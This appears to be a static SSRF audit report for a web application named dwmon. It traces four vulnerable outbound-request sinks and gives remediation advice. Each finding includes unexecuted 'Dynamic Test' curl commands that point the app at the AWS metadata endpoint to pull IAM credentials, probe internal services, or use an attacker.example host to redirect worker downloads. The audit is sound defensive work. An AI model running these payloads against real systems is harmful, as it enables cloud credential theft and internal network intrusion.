# SSRF Analysis Results: dwmon

## Executive Summary

- Outbound call sites analyzed: 14
- Vulnerable: 3
- Likely Vulnerable: 1
- Not Vulnerable: 2
- Needs Manual Review: 0

**Highest severity: High**

All exploitable sinks are gated behind the `Admin` role (or an API key carrying the `admin` scope), because every SSRF-capable input is written through `POST/PATCH /api/v1/sources` or `PATCH /api/v1/settings`. The findings are therefore *privileged SSRF / post-compromise lateral-movement* primitives rather than unauthenticated SSRF. They remain significant because:

- The `api` container and both workers share the default Docker bridge network with `postgres` and `redis`, and `docker-compose.yml` defines no egress restrictions, no `internal:` network, and no metadata-endpoint blocking.
- The host is a cloud VM (AWS), so `169.254.169.254` is reachable from inside the containers unless IMDSv2-only is enforced.
- Response-content and error-message read-back channels exist, turning blind SSRF into a full-read primitive in at least one case.
- An admin-scoped API key is a bearer credential that can be stolen or leaked; it grants the same SSRF capability as an interactive admin session.

---

## Findings

### [VULNERABLE] SSRF-01 — `web_bs4` collector fetches a fully admin-controlled URL with response read-back

- **File**: `backend/app/collectors/web_bs4.py` (lines 19-27, 42, 57-60, 91-106); sink reached from `backend/app/pipeline/runner.py` (lines 103, 112) and `backend/app/api/pipeline_routers.py` (lines 178-262)
- **Endpoint / function**: `POST /api/v1/sources` / `PATCH /api/v1/sources/{source_id}` (write) → `POST /api/v1/sources/{source_id}/test` and `POST /api/v1/sources/{source_id}/run` (trigger) → `WebBs4Collector.collect` → `WebBs4Collector._fetch_text`
- **Issue**: The `config.base_url` value is arbitrary admin-supplied JSON that is passed verbatim as the destination of an `httpx` GET. There is no host allowlist, no URL-prefix allowlist, no scheme restriction, and no private-range blocklist. The default client path additionally sets `follow_redirects=True`, so an attacker-controlled redirect chain extends the reach of the request.
- **Taint trace**:
  1. `POST /api/v1/sources` body `{"kind": "web_bs4", "config": {"base_url": "<attacker URL>", ...}}` — `SourceCreateRequest.config` is `dict[str, Any]`; `_validate_source_config` (`pipeline_routers.py:36-41`) only type-checks `exclude_filename_keywords` and returns `v` unchanged.
  2. `Source.config = body.config` persisted to PostgreSQL (`pipeline_routers.py:194`).
  3. `POST /api/v1/sources/{id}/test` builds a `PipelineRunner` **inside the API process** (`_build_runner`, `pipeline_routers.py:139-166`) and calls `run_source(..., dry_run=True)`.
  4. `runner.py:103` `cfg = {**source.config, **(config_override or {})}`.
  5. `runner.py:112` `plugin.collect(cfg, ...)`.
  6. `web_bs4.py:42` `base_url = str(config["base_url"])`; `web_bs4.py:58-59` builds `page_url`; `web_bs4.py:60` `await self._fetch_text(page_url, headers=headers)`.
  7. `web_bs4.py:21` / `web_bs4.py:25` `client.get(url, ...)` — the outbound request.
  8. Note `dry_run` does **not** suppress the fetch: `collect()` issues the HTTP request unconditionally and only skips the checkpoint update (`web_bs4.py:114`).
- **Impact**: Full-read SSRF from the `api` container.
  - **Content exfiltration**: with `config = {"base_url": "<internal URL>", "item_selector": "html", "fields": {"domain": "title", "username": "body"}}`, `_extract_field` returns the entire response body text as the observation `username`. The pipeline's `process` stage accepts it (`normalize_domain_and_url` on the title yields a non-empty host; `is_excluded_match` uses only `scope_rules.exclusion_patterns`, which the same admin can clear via `PATCH /api/v1/settings`). `runner.py:274-282` then emits `run.metrics["sample"] = [{"domain": ..., "username": <full response body>, "password_masked": ...}]`, which is returned to the caller in `PipelineRunOut.metrics` from `POST /api/v1/sources/{id}/test`. This reads arbitrary internal HTTP responses (cloud metadata IAM credentials, internal admin panels, Redis/Postgres HTTP front-ends).
  - **Internal port/service scanning**: failures are recorded as `run.error_summary = f"fetch failed: {exc}"` (`runner.py:137`) and in the fetch-stage `log_excerpt` (`runner.py:131`). `GET /api/v1/runs/{run_id}/stages` requires only `get_current_user` (`pipeline_routers.py:282-289`), so **any authenticated user, including read-only**, can read the error text and timing of an admin-triggered scan — a cross-privilege information channel.
  - **Header injection amplifier**: `config.headers` (`web_bs4.py:50`) is sent verbatim to the SSRF target, allowing an attacker to attach `Authorization`/`Cookie` headers to internal requests.
- **Mitigation present**: None. No allowlist, no scheme check, no IP blocklist, no DNS-resolution check.
- **Remediation**:
  - Introduce a strict destination allowlist (permitted hostnames/URL prefixes) enforced at **write time** in `_validate_source_config` and again at **fetch time** in `WebBs4Collector._fetch_text`.
  - Reject non-`http`/`https` schemes and reject literal private/loopback/link-local addresses.
  - If a blocklist must be used, resolve the hostname and pin the resolved IP for the actual request (a resolve-then-check without pinning is bypassable via DNS rebinding — the TOCTOU window applies here).
  - Set `follow_redirects=False`, or re-validate every redirect hop against the allowlist.
  - Do not echo fetched response content into `run.metrics["sample"]` for arbitrary `item_selector`/`fields` configurations.
- **Dynamic Test** (not executed — static assessment only):
  ```
  # 1. Create the source
  curl -X POST https://dwmon.example/api/v1/sources \
    -H "Authorization: Bearer $ADMIN_TOKEN" -H 'Content-Type: application/json' \
    -d '{"name":"ssrf-probe","kind":"web_bs4","queue":"fast","enabled":true,
         "cron_expr":"0 5 * * *","catch_up":false,
         "config":{"base_url":"http://169.254.169.254/latest/meta-data/iam/security-credentials/",
                   "item_selector":"html","fields":{"domain":"title","username":"body"}}}'

  # 2. Trigger the dry run and read metrics.sample[].username
  curl -X POST https://dwmon.example/api/v1/sources/<SOURCE_ID>/test \
    -H "Authorization: Bearer $ADMIN_TOKEN"
  # Look for: response JSON -> metrics.sample[0].username containing the IAM role list.
  # Alternative blind probe: base_url = "http://postgres:5432/" and inspect
  # GET /api/v1/runs/<RUN_ID>/stages -> log_excerpt / error_summary.
  ```

---

### [VULNERABLE] SSRF-02 — `secretline` collector's `base_url` is admin-controlled and reaches `urllib.request.OpenerDirector.open` (arbitrary scheme and host)

- **File**: `backend/app/collectors/custom/secretline.py` (lines 110-160, 218, 227, 237, 273, 276-278, 291)
- **Endpoint / function**: `POST/PATCH /api/v1/sources` (write) → `POST /api/v1/sources/{id}/test` or `/run`, or the scheduled `run_source_job` → `SecretlineCollector._collect_sync` → `_build_authenticated_opener` / `opener.open`
- **Issue**: `config["base_url"]` overrides the hardcoded `https://secretline.top` default and is used to construct six separate outbound URLs (`/`, `/register` GET, `/register` POST, `/?page=N`, `/file/{fid}` GET, `/like/file/{fid}` POST). No allowlist, scheme restriction, or address validation is applied. Because `urllib.request.build_opener()` installs the default handler chain (`HTTPHandler`, `HTTPSHandler`, `FTPHandler`, `FileHandler`, `DataHandler`, `UnknownHandler`) in addition to the `HTTPCookieProcessor`, the destination is not limited to HTTP(S) — `ftp://` and `data:` destinations are also reachable, and `urllib`'s `HTTPRedirectHandler` follows redirects by default.
- **Taint trace**:
  1. `POST /api/v1/sources` with `{"kind":"secretline","config":{"base_url":"http://169.254.169.254"}}` — `config` is unvalidated arbitrary JSON (`pipeline_routers.py:36-41`).
  2. Stored in `sources.config` (`pipeline_routers.py:194` / `:223`).
  3. `runner.py:103` merges `source.config` into `cfg`; `runner.py:112` calls `plugin.collect(cfg, ...)`.
  4. `secretline.py:218` `base_url = str(config.get("base_url") or _BASE_URL).rstrip("/")`.
  5. `secretline.py:227` `opener = self._opener_factory(cookie_path, base_url)` → `_build_authenticated_opener`.
  6. `secretline.py:138` `opener.open(f"{base_url}/", timeout=20)`; `:142` `opener.open(f"{base_url}/register", ...)`; `:152` `opener.open(urllib.request.Request(f"{base_url}/register", data=body), ...)`; `:237` `opener.open(f"{base_url}/?page={page}", ...)`; `:273` and `:291` `opener.open(f"{base_url}/file/{fid}", ...)`; `:276-278` `opener.open(Request(f"{base_url}/like/file/{fid}", data=b""), ...)`.
- **Impact**:
  - Blind SSRF to arbitrary internal hosts and ports from the `api` / `worker-fast` / `worker-heavy` containers, with an error-based oracle: `runner.py:131` and `:137` persist `f"{type(exc).__name__}: {exc}"` into the fetch-stage `log_excerpt` and `run.error_summary`, readable via `GET /api/v1/runs/{run_id}/stages` (authenticated, any role) and `GET /api/v1/runs`.
  - Non-HTTP scheme reach: `ftp://` destinations are handled by `FTPHandler`, enabling FTP-based SSRF and internal FTP service probing. `file://` is also accepted by the opener; direct arbitrary-file read is impractical because every call site appends a mandatory path suffix (`/`, `/register`, `/?page=N`, `/file/{fid}`, `/like/file/{fid}`), but the scheme is not blocked and local-file probing is possible.
  - **Credential/registration side effect**: when the target does not look like a logged-in session, `_build_authenticated_opener` (`secretline.py:142-152`) attempts a full account-registration POST against the attacker-chosen host, sending a generated username and password to it, and `secretline.py:154` raises `RuntimeError(f"Secretline auto-registration failed at {resp.geturl()}")`, which leaks the **post-redirect final URL** into `run.error_summary`.
  - Redirect-chain following (`urllib` default) lets an external host bounce the request to an internal target after any write-time checks.
- **Mitigation present**: None.
- **Remediation**:
  - Remove `base_url` from the admin-editable `secretline` config, or pin it to a strict allowlist of permitted Secretline hostnames.
  - Build the opener with an explicit handler set (`HTTPHandler`, `HTTPSHandler`, `HTTPCookieProcessor`) so `FTPHandler`/`FileHandler`/`DataHandler` are not installed.
  - Install a redirect handler that re-validates each hop against the allowlist.
  - Do not include the resolved post-redirect URL or raw exception text in run logs.
- **Dynamic Test** (not executed — static assessment only):
  ```
  curl -X PATCH https://dwmon.example/api/v1/sources/<SECRETLINE_SOURCE_ID> \
    -H "Authorization: Bearer $ADMIN_TOKEN" -H 'Content-Type: application/json' \
    -d '{"config":{"base_url":"http://169.254.169.254"}}'

  curl -X POST https://dwmon.example/api/v1/sources/<SECRETLINE_SOURCE_ID>/test \
    -H "Authorization: Bearer $ADMIN_TOKEN"

  # Then, as ANY authenticated user:
  curl https://dwmon.example/api/v1/runs/<RUN_ID>/stages -H "Authorization: Bearer $READONLY_TOKEN"
  # Look for: fetch-stage log_excerpt / error_summary revealing connection outcomes,
  # and "Secretline auto-registration failed at <post-redirect URL>".
  ```

---

### [VULNERABLE] SSRF-03 — Stored webhook URL is used verbatim as an outbound POST destination with no validation

- **File**: `backend/app/publishers/sinks.py` (lines 41-47, 74-79); written via `backend/app/api/schemas.py` (line 154) and `backend/app/services/reclassify_service.py` (lines 83-85); triggered from `backend/app/pipeline/runner.py` (lines 307, 317-320)
- **Endpoint / function**: `PATCH /api/v1/settings` (write) → `ReclassifyService.update_settings` → `CompositePublisher._dispatch` → `WebhookPublisher.publish`
- **Issue**: `output_settings` is accepted as an unconstrained `dict[str, Any]` and stored in `scope_rules.output_settings`. The `webhook_url` key is later passed straight to `httpx.AsyncClient.post`. No host allowlist, no scheme restriction, and no address validation is applied at write time or read time.
- **Taint trace**:
  1. `PATCH /api/v1/settings` body `{"output_settings": {"webhook_enabled": true, "webhook_url": "http://169.254.169.254/latest/api/token", "event_schema": "dwmon"}}` — `ScopeSettingsUpdateRequest.output_settings: dict[str, Any] | None` (`schemas.py:154`) applies no validation.
  2. `routers.py:488` passes it to `ReclassifyService.update_settings`, which assigns `rule.output_settings = output_settings` verbatim (`reclassify_service.py:83-85`) and persists it.
  3. On every non-dry-run pipeline run that produces findings, `runner.py:307` / `:317-320` call `publish_finding` / `publish_run` with `rule.output_settings`.
  4. `sinks.py:77-79` `webhook_url = output_settings.get("webhook_url")` → `await self._webhook.publish(str(webhook_url), payload)`.
  5. `sinks.py:43` / `:47` `client.post(url, json=payload, timeout=15.0)` — the outbound request.
- **Impact**: Blind SSRF from the `api` and worker containers to any host, port, and scheme `httpx` accepts (`http`/`https`). Because the payload is a POST with a JSON body, this is usable for internal service invocation (e.g., POSTing to an internal Redis/HTTP control endpoint, an internal admin API, or an IMDSv2 token endpoint) rather than only GET-based probing. It also converts the pipeline into an outbound-request amplifier: every ingested finding triggers a request to the configured destination. The response body is not returned to the caller (`resp.raise_for_status()` only), so the primitive is blind; failures surface as an unhandled exception propagating out of `run_source` (the OUTPUT stage is not wrapped in a try/except), producing a `500` from `POST /api/v1/sources/{id}/run`.
- **Mitigation present**: None. `webhook_enabled` must be `true` for the request to fire, but that flag is set in the same unvalidated `output_settings` dictionary.
- **Remediation**:
  - Validate `output_settings.webhook_url` at write time against a strict host/prefix allowlist (or a dedicated admin-managed allowlist of SIEM endpoints) and reject non-`https` schemes.
  - Re-validate at read time in `CompositePublisher._dispatch` before the request.
  - Consider a DNS-resolve-and-pin approach if a blocklist of private ranges must be used, and note the DNS-rebinding TOCTOU window that a pure resolve-then-check leaves open.
  - Add a `follow_redirects=False` policy and an explicit connect/read timeout budget.
- **Dynamic Test** (not executed — static assessment only):
  ```
  curl -X PATCH https://dwmon.example/api/v1/settings \
    -H "Authorization: Bearer $ADMIN_TOKEN" -H 'Content-Type: application/json' \
    -d '{"output_settings":{"redis_streams_enabled":true,"webhook_enabled":true,
         "webhook_url":"http://169.254.169.254/latest/api/token","event_schema":"dwmon"}}'

  # Trigger any non-dry-run pipeline that ingests at least one finding:
  curl -X POST https://dwmon.example/api/v1/sources/<SOURCE_ID>/run \
    -H "Authorization: Bearer $ADMIN_TOKEN"
  # Look for: an outbound POST from the api/worker container to the configured
  # internal destination (observe with tcpdump on the docker bridge).
  ```

---

### [LIKELY VULNERABLE] SSRF-04 — Secretline mirror downloaders (`curl` / `megadl`) fetch destinations scraped from a remote page

- **File**: `backend/app/collectors/custom/secretline.py` (lines 66-78, 163-210, 273-301)
- **Endpoint / function**: `SecretlineCollector.extract_mirrors` → `SecretlineCollector._download_file`, invoked from `SecretlineCollector._collect_sync`
- **Issue**: The mirror URLs passed to `curl` and `megadl` are not admin-supplied directly; they are `href` attributes scraped from the HTML returned by `opener.open(f"{base_url}/file/{fid}")`. Two of the three branches store the scraped `href` **verbatim** (`mediafire` and `mega`); only the `pixeldrain` branch rebuilds a fixed `https://pixeldrain.com/api/file/{fid}` prefix. The scraped value is used as the destination of `subprocess.run(["curl", "-sSLf", ...])` and `subprocess.run(["megadl", "--path", ..., url])` with no validation. `curl -L` follows redirects, so the effective destination can differ from the scraped one.
- **Taint trace**:
  1. `secretline.py:273` fetches `f"{base_url}/file/{fid}"`; `base_url` is admin-controlled (see SSRF-02).
  2. `secretline.py:274` `mirrors = self.extract_mirrors(html)`.
  3. `secretline.py:69-77` `extract_mirrors` stores the raw `href` for `mediafire` (`if "mediafire.com/file/" in href`) and `mega` (`if "mega.nz/" in href`) — a substring check only, so `http://169.254.169.254/latest/meta-data/?x=mediafire.com/file/` passes and is stored unchanged.
  4. `secretline.py:301` `ok = self._downloader(mirrors, dest, max_bytes)`.
  5. `secretline.py:180-185` `subprocess.run(["curl", "-sSLf", ..., mirrors["mediafire"]])`; `secretline.py:188` `subprocess.run(curl_flags + ["-o", str(dest), m.group(1)])` (destination regex-extracted from the probe output); `secretline.py:196` `subprocess.run(["megadl", "--path", str(dest), mirrors["mega"]])`; `secretline.py:204` `subprocess.run(curl_flags + ["-o", str(dest), mirrors["pixeldrain"]])`.
- **Concern**:
  - The immediate taint source is an **external service** (trust boundary 6 in `sast/architecture.md`: "Telegram messages/files, web HTML, Secretline pages, mirror downloads … are untrusted input"). A compromised, spoofed, or attacker-operated upstream page — or simply an admin who points `base_url` at an attacker-controlled host via SSRF-02 — can direct the worker to `curl` or `megadl` any internal URL.
  - The response body is **not** returned to the API caller, so this is a blind SSRF; however, the downloaded bytes are written to `dest` under the scratch directory and then scanned with `rg` (`secretline.py:307`), and hit lines that parse as ULP are converted into findings and surfaced through the findings API. That provides a conditional read channel for responses whose content happens to parse as `host:user:password`.
  - The `curl` argument vector is a list (no shell), so this is not command injection; the risk is purely the destination.
- **Mitigation present**: None on the destination. Only a substring gate on the `href` (`"mediafire.com/file/" in href`, `"mega.nz/" in href`, `"pixeldrain.com/u/" in href`), which is trivially satisfied by an attacker-controlled URL that merely contains the substring.
- **Remediation**:
  - Parse each scraped `href` with `urlparse` and require an exact host match against a strict allowlist (`www.mediafire.com`, `mega.nz`, `pixeldrain.com`) plus an `https` scheme before use.
  - Replace the substring checks in `extract_mirrors` with parsed-host equality checks.
  - Drop `-L` from the `curl` flags, or re-validate every redirect hop.
  - Consider removing `megadl` (a third-party binary handling arbitrary URLs) from the download chain.
- **Dynamic Test** (not executed — static assessment only):
  ```
  # Serve an HTML page at an attacker-controlled base_url containing:
  #   <a href="http://169.254.169.254/latest/meta-data/?x=mediafire.com/file/">x</a>
  # then:
  curl -X PATCH https://dwmon.example/api/v1/sources/<SECRETLINE_SOURCE_ID> \
    -H "Authorization: Bearer $ADMIN_TOKEN" -H 'Content-Type: application/json' \
    -d '{"config":{"base_url":"http://attacker.example"}}'
  curl -X POST https://dwmon.example/api/v1/sources/<SECRETLINE_SOURCE_ID>/run \
    -H "Authorization: Bearer $ADMIN_TOKEN"
  # Look for: an outbound curl from the worker container to 169.254.169.254
  # (observe with tcpdump on the docker bridge).
  ```

---

### [NOT VULNERABLE] HIBP Pwned Passwords k-anonymity range lookup

- **File**: `backend/app/enrichers/hibp.py` (lines 14, 22-31)
- **Endpoint / function**: `HibpRangeEnricher.lookup_password`, invoked from `backend/app/pipeline/runner.py:193`
- **Reason**: The destination host is a hardcoded constant (`BASE_URL = "https://api.pwnedpasswords.com/range"`). Only the path segment varies, and it is the first five characters of an uppercase SHA-1 hex digest of a password — a value space of `[0-9A-F]{5}` that cannot alter the scheme, host, port, or path structure. There is no user influence over the destination.

### [NOT VULNERABLE] Telethon MTProto entity resolution and media download

- **File**: `backend/app/collectors/telegram_channel.py` (lines 199, 226-227, 273)
- **Endpoint / function**: `TelegramChannelCollector.collect`
- **Reason**: `config["channel"]` is admin-controlled and is passed to `client.get_entity(target)`, but the transport endpoint is fixed by the Telethon library to Telegram's MTProto servers — the attacker controls an entity identifier, not a network destination. `client.download_media(msg, file=str(dest))` likewise targets Telegram's servers. This is not SSRF. (Separately, an admin-controlled channel identifier is a Telegram-side enumeration/abuse concern, and `config["session_path"]`/`config["scratch_dir"]` are filesystem concerns outside this skill's scope — see the path-traversal and RCE skills.)

---

## Cross-Cutting Notes

1. **No egress controls in deployment.** `docker-compose.yml` defines no `internal:` networks, no egress firewall rules, and no metadata-endpoint blocking. The `api`, `scheduler`, `worker-fast`, and `worker-heavy` containers all sit on the default bridge network alongside `postgres` and `redis`, and `api` additionally publishes `8000:8000` on the host. Every SSRF sink above therefore has reach to internal services and, on a cloud host, to `169.254.169.254`.
2. **Write-time validation is the single missing control.** `_validate_source_config` (`backend/app/api/pipeline_routers.py:36-41`) is the only source-config validator and it checks exactly one key. `ScopeSettingsUpdateRequest.output_settings` (`backend/app/api/schemas.py:154`) is an unconstrained `dict[str, Any]`. Centralising destination validation there would close SSRF-01, SSRF-02, and SSRF-03 simultaneously.
3. **Cross-privilege read-back channel.** `GET /api/v1/runs`, `GET /api/v1/runs/{run_id}/stages`, and `GET /api/v1/runs/{run_id}/logs` require only `get_current_user` (`pipeline_routers.py:265-310`), so a read-only user can observe the `error_summary` and `log_excerpt` produced by an admin's SSRF probe. This is a secondary information-disclosure issue that amplifies all four findings.
4. **Dry run is not a safety boundary.** `dry_run=True` still performs every outbound fetch in `web_bs4` and `secretline` (only checkpoint persistence and DB ingestion are skipped), so `POST /api/v1/sources/{id}/test` is a fully functional SSRF trigger.
5. **Client-side fetches are out of scope.** `frontend/src/api/client.ts` issues only same-origin requests to `/api/v1`, and `frontend/nginx.conf` `proxy_pass http://api:8000/api/` is a fixed upstream with no variable interpolation. No SSRF in the browser or proxy tier.
